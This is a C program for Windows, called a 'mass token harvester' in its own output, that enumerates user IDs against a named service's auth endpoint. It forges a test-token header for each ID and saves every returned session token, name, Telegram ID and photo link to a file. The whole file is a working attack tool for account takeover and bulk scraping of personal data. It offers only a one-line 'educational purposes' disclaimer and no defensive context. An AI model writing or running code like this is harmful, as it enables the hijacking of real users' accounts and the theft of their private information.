#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <ctype.h>
#include <windows.h>
#include <wininet.h>
#include <process.h>

#pragma comment(lib, "wininet.lib")

#define BASE_URL "https://api.ashqua.ru/auth/test-token"
#define THREAD_COUNT 10
#define REQUESTS_PER_SECOND 10
#define OUTPUT_FILE "harvested_tokens.txt"
#define USER_AGENT "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
#define MIN(a,b) ((a) < (b) ? (a) : (b))

// Глобальные переменные
volatile LONG found_tokens = 0;
volatile LONG total_requests = 0;
volatile LONG current_id = 0;
HANDLE output_mutex;
FILE* token_file;

typedef struct {
    int thread_id;
    int start_id;
    int end_id;
} thread_params;

// Функция для выполнения HTTP GET запроса
int make_request(int user_id, char* response_buffer, int buffer_size) {
    HINTERNET hSession = InternetOpenA(USER_AGENT, INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hSession) return -1;

    char headers[512];
    sprintf(headers,
            "x-test-token: test:%d\r\n"
            "Accept: application/json\r\n"
            "Referer: https://app.ashqua.ru\r\n"
            "Origin: https://app.ashqua.ru\r\n",
            user_id);

    HINTERNET hConnect = InternetOpenUrlA(hSession, BASE_URL, headers, -1, 
                                         INTERNET_FLAG_SECURE | INTERNET_FLAG_RELOAD, 0);
    
    if (!hConnect) {
        InternetCloseHandle(hSession);
        return -1;
    }

    // Читаем ответ
    DWORD bytes_read;
    int total_bytes = 0;
    while (InternetReadFile(hConnect, response_buffer + total_bytes, buffer_size - total_bytes - 1, &bytes_read) && bytes_read > 0) {
        total_bytes += bytes_read;
        if (total_bytes >= buffer_size - 1) break;
    }
    response_buffer[total_bytes] = '\0';

    // Получаем HTTP статус код
    DWORD status_code = 0;
    DWORD size = sizeof(DWORD);
    HttpQueryInfo(hConnect, HTTP_QUERY_STATUS_CODE | HTTP_QUERY_FLAG_NUMBER, 
                  &status_code, &size, NULL);

    InternetCloseHandle(hConnect);
    InternetCloseHandle(hSession);

    return status_code;
}

static const char* find_json_key(const char* response, const char* key) {
    const char* pos = strstr(response, key);
    if (!pos) return NULL;
    pos = strchr(pos, ':');
    if (!pos) return NULL;
    return pos + 1;
}

int extract_json_string(const char* response, const char* key, char* output, int output_size) {
    const char* pos = find_json_key(response, key);
    if (!pos) return 0;

    while (*pos && isspace((unsigned char)*pos)) pos++;
    if (*pos != '"') return 0;
    pos++;

    const char* end = pos;
    while (*end && *end != '"') {
        if (*end == '\\' && *(end + 1)) end += 2;
        else end++;
    }
    if (*end != '"') return 0;

    int len = (int)(end - pos);
    if (len >= output_size) return 0;
    strncpy_s(output, output_size, pos, len);
    output[len] = '\0';
    return 1;
}

int extract_json_number(const char* response, const char* key, char* output, int output_size) {
    const char* pos = find_json_key(response, key);
    if (!pos) return 0;

    while (*pos && isspace((unsigned char)*pos)) pos++;
    const char* end = pos;
    if (*end == '-') end++;
    while (*end && isdigit((unsigned char)*end)) end++;

    int len = (int)(end - pos);
    if (len <= 0 || len >= output_size) return 0;
    strncpy_s(output, output_size, pos, len);
    output[len] = '\0';
    return 1;
}

int extract_json_photos(const char* response, const char* key, char* output, int output_size) {
    const char* pos = find_json_key(response, key);
    if (!pos) return 0;

    const char* open = strchr(pos, '[');
    if (!open) return 0;
    open++;

    char temp[1024] = {0};
    int written = 0;
    int first = 1;

    while (*open && *open != ']') {
        if (*open == '"') {
            open++;
            const char* end = strchr(open, '"');
            if (!end) break;
            int len = (int)(end - open);
            if (len > 0) {
                if (!first) {
                    if (written + 2 < (int)sizeof(temp)) {
                        temp[written++] = ',';
                        temp[written++] = ' ';
                    } else {
                        break;
                    }
                }
                int copy = MIN(len, (int)sizeof(temp) - written - 1);
                strncpy_s(temp + written, sizeof(temp) - written, open, copy);
                written += copy;
                temp[written] = '\0';
                first = 0;
            }
            open = end + 1;
        } else {
            open++;
        }
    }

    if (written == 0) return 0;
    strncpy_s(output, output_size, temp, written);
    output[written] = '\0';
    return 1;
}

// Worker thread функция
unsigned __stdcall worker_thread(void* param) {
    thread_params* params = (thread_params*)param;
    char response[8192];
    char token[1024];
    char name[256];
    char telegram[64];
    char photos[1024];
    
    printf("[Thread %d] Started scanning IDs %d to %d\n", 
           params->thread_id, params->start_id, params->end_id);
    
    for (int i = params->start_id; i <= params->end_id; i++) {
        int user_id = i;
        Sleep(1000);
        int status = make_request(user_id, response, sizeof(response));
        InterlockedIncrement(&total_requests);
        
        if (status == 200) {
            if (extract_json_string(response, "\"token\"", token, sizeof(token))) {
                extract_json_string(response, "\"name\"", name, sizeof(name));
                extract_json_number(response, "\"telegram\"", telegram, sizeof(telegram));
                extract_json_photos(response, "\"photos\"", photos, sizeof(photos));
                
                if (name[0] == '\0') strcpy_s(name, sizeof(name), "N/A");
                if (telegram[0] == '\0') strcpy_s(telegram, sizeof(telegram), "N/A");
                if (photos[0] == '\0') strcpy_s(photos, sizeof(photos), "N/A");
                
                // Сохраняем токен и дополнительные поля в файл
                WaitForSingleObject(output_mutex, INFINITE);
                fprintf(token_file, "ID: %d | Name: %s | Telegram: %s | Token: %s | Photos: %s\n",
                        user_id, name, telegram, token, photos);
                fflush(token_file);
                ReleaseMutex(output_mutex);
                
                InterlockedIncrement(&found_tokens);
                printf("[+] Found token for ID %d (Name: %s, Telegram: %s)\n", user_id, name, telegram);
            }
        }
        
        // Rate limiting
        if (total_requests % REQUESTS_PER_SECOND == 0) {
            Sleep(2000); // Пауза каждые N запросов
        }
        
        // Прогресс
        if ((i - params->start_id) % 100 == 0) {
            printf("[Thread %d] Progress: %d/%d (Found: %ld)\n", 
                   params->thread_id, i - params->start_id, 
                   params->end_id - params->start_id, found_tokens);
        }
    }
    
    free(params);
    return 0;
}

int main(int argc, char* argv[]) {
    printf("=== MASS TOKEN HARVESTER FOR ASHQUA ===\n");
    printf("🔥 WARNING: This tool is for educational/research purposes only!\n\n");
    
    int start_id = 25000;
    int end_id = 30000;
    
    if (argc >= 3) {
        start_id = atoi(argv[1]);
        end_id = atoi(argv[2]);
    }
    
    printf("Scanning IDs from %d to %d\n", start_id, end_id);
    printf("Using %d concurrent threads\n", THREAD_COUNT);
    
    // Создаем файл для сохранения токенов
    if (fopen_s(&token_file, OUTPUT_FILE, "w") != 0 || !token_file) {
        printf("[-] Failed to create output file\n");
        return 1;
    }
    
    output_mutex = CreateMutex(NULL, FALSE, NULL);
    
    // Вычисляем диапазон для каждого потока
    int range_per_thread = (end_id - start_id + 1) / THREAD_COUNT;
    
    HANDLE threads[THREAD_COUNT];
    
    // Запускаем worker threads
    for (int i = 0; i < THREAD_COUNT; i++) {
        thread_params* params = (thread_params*)malloc(sizeof(thread_params));
        params->thread_id = i;
        params->start_id = start_id + (i * range_per_thread);
        params->end_id = (i == THREAD_COUNT - 1) ? end_id : 
                         (start_id + ((i + 1) * range_per_thread) - 1);
        
        threads[i] = (HANDLE)_beginthreadex(NULL, 0, worker_thread, params, 0, NULL);
        if (threads[i] == 0) {
            printf("[-] Failed to create thread %d\n", i);
        }
    }
    
    // Ждем завершения всех потоков
    WaitForMultipleObjects(THREAD_COUNT, threads, TRUE, INFINITE);
    
    // Закрываем handles
    for (int i = 0; i < THREAD_COUNT; i++) {
        if (threads[i]) CloseHandle(threads[i]);
    }
    
    CloseHandle(output_mutex);
    fclose(token_file);
    
    printf("\n=== SCAN COMPLETE ===\n");
    printf("Total requests: %ld\n", total_requests);
    printf("Tokens found: %ld\n", found_tokens);
    printf("Results saved to: %s\n", OUTPUT_FILE);
    
    return 0;
}
